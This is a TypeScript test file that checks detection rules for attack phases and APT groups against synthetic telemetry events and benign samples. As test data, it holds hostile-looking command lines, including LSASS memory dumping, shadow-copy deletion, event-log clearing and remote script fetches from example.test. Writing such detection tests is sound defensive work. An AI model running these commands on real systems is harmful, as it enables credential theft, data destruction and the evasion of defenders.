import assert from "node:assert/strict"
import { describe, it } from "node:test"
import { aptRules, phaseFromRuleTitle, phases, type AptId, type PhaseId } from "../lib/data"
import { evaluateRuleAgainstEvent } from "../lib/detection-engine"
import { validateElkQuery } from "../lib/sigma-converter"
import type { TelemetryEvent } from "../lib/types"
import { event, rule } from "./helpers"

type Sample = Partial<TelemetryEvent> | Array<Partial<TelemetryEvent>>

const proc = (processName: string, commandLine?: string, parentProcessName?: string): Partial<TelemetryEvent> => ({
  category: "process",
  eventCode: 1,
  processName,
  commandLine,
  parentProcessName,
  userId: "CORP\\alice",
})

/** One realistic event (or ordered chain of events) that each bundled rule must catch. */
const phaseSamples: Record<PhaseId, Sample[]> = {
  reconnaissance: [
    proc("net.exe", "net.exe user /domain"),
    proc("wmic.exe", "wmic useraccount get name"),
    { category: "process", eventCode: 4104, eventProvider: "Microsoft-Windows-PowerShell", message: "Get-ADUser -Filter *" },
  ],
  "initial-access": [
    proc("powershell.exe", "powershell.exe -enc SQBFAFgA"),
    proc("mshta.exe", "mshta.exe http://example.test/a.hta"),
    proc("powershell.exe", "powershell.exe", "winword.exe"),
  ],
  execution: [
    proc("powershell.exe", "powershell Invoke-WebRequest http://example.test"),
    proc("cmd.exe", "cmd.exe /c whoami", "w3wp.exe"),
    proc("rundll32.exe", "rundll32.exe C:\\Users\\Public\\x.dll,Start"),
  ],
  persistence: [
    {
      category: "registry",
      eventCode: 13,
      registryPath: "HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
      imagePath: "C:\\Users\\Public\\x.exe",
    },
    { category: "security", eventCode: 4698, taskName: "\\Updater" },
  ],
  "privilege-escalation": [
    proc("procdump.exe", "procdump.exe -ma lsass.exe"),
    { category: "security", eventCode: 7045, imagePath: "C:\\Windows\\Temp\\svc.exe" },
  ],
  "lateral-movement": [
    { category: "authentication", eventCode: 4624, logonType: "10", userId: "CORP\\alice" },
    proc("psexecsvc.exe"),
  ],
  discovery: [proc("ipconfig.exe", "ipconfig /all"), proc("wevtutil.exe", "wevtutil qe Security")],
  exfiltration: [proc("7z.exe", "7z.exe a -psecret out.7z C:\\data"), proc("certutil.exe", "certutil -encode a b")],
  "impact-cleanup": [
    { category: "security", eventCode: 1102 },
    proc("vssadmin.exe", "vssadmin delete shadows /all /quiet"),
  ],
}

const internal = { category: "network" as const, sourceIp: "10.0.0.5", destinationIp: "10.0.0.9" }

const aptSamples: Record<AptId, Sample[]> = {
  apt29: [
    { ...internal, destinationPort: 445 },
    proc("cmd.exe", "cmd.exe /c x", "SolarWinds.BusinessLayerHostx64.exe"),
    proc("pwsh.exe", "pwsh -EncodedCommand SQBFAFgA"),
    { category: "registry", registryPath: "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\WMI\\Subscription\\x" },
  ],
  apt28: [
    [
      { category: "email", attachmentName: "invoice.docm", macroEnabled: true, userId: "alice" },
      proc("powershell.exe", "powershell", "WINWORD.EXE"),
    ],
    proc("psexec.exe", "psexec.exe \\\\srv01 -s cmd.exe"),
    { category: "network", direction: "outbound", destinationInternal: false, bytesOut: 50_000_000, bytesIn: 1000 },
  ],
  apt10: [
    [{ category: "file", fileExtension: "iso", userId: "alice" }, proc("rundll32.exe", "rundll32 x.dll,a", "explorer.exe")],
    { category: "file", fileExtension: "dll", filePath: "C:\\ProgramData\\app\\version.dll" },
    proc("cmd.exe", "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1 2>&1", "wmiprvse.exe"),
  ],
  "volt-typhoon": [
    { ...internal, destinationPort: 8080 },
    proc("powershell.exe", "powershell Get-ChildItem C:\\ -Recurse"),
    { category: "network", processName: "certutil.exe", destinationInternal: false, bytesOut: 10, bytesIn: 1 },
  ],
  oilrig: [
    [{ category: "email", attachmentName: "x.lnk", userId: "alice" }, proc("cmd.exe", "cmd", "OUTLOOK.EXE")],
    {
      category: "registry",
      registryPath: "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tasks\\{1}",
      registryValueData: "powershell -w hidden",
    },
    proc("cmd.exe", "cmd /c wevtutil cl Application"),
  ],
}

const benign: Array<Partial<TelemetryEvent>> = [
  proc("chrome.exe", "chrome.exe --type=renderer", "explorer.exe"),
  proc("cmd.exe", "cmd.exe", "explorer.exe"),
  {
    category: "network",
    sourceIp: "10.0.0.5",
    destinationIp: "93.184.216.34",
    destinationPort: 443,
    processName: "chrome.exe",
    bytesOut: 900,
    bytesIn: 90_000,
  },
  { category: "authentication", eventCode: 4624, logonType: "2", userId: "CORP\\alice" },
  { category: "file", filePath: "C:\\Program Files\\App\\app.dll", fileExtension: "dll" },
]

function fires(query: string, sample: Sample): boolean {
  const events = (Array.isArray(sample) ? sample : [sample]).map((s, i) =>
    event({ timestamp: `2026-01-01T10:0${i}:00Z`, ...s }),
  )
  return evaluateRuleAgainstEvent(rule(query), events[events.length - 1], [], events.slice(0, -1)).matched
}

const groups = [
  ...phases.map((p) => ({ name: p.name, rules: p.rules, samples: phaseSamples[p.id] })),
  ...(Object.keys(aptRules) as AptId[]).map((id) => ({
    name: aptRules[id].name,
    rules: aptRules[id].rules,
    samples: aptSamples[id],
  })),
]

for (const group of groups) {
  describe(group.name, () => {
    group.rules.forEach((r, i) => {
      it(`rule ${i + 1} is valid and catches its sample`, () => {
        assert.deepEqual(validateElkQuery(r.query).errors, [])
        assert.ok(group.samples[i], "missing sample")
        assert.equal(fires(r.query, group.samples[i]), true)
      })
      it(`rule ${i + 1} ignores ordinary activity`, () => {
        for (const e of benign) assert.equal(fires(r.query, e), false, JSON.stringify(e))
      })
    })
  })
}

it("every APT rule title names a lifecycle phase", () => {
  for (const apt of Object.values(aptRules)) {
    for (const r of apt.rules) assert.ok(phaseFromRuleTitle(r.title), r.title)
  }
})
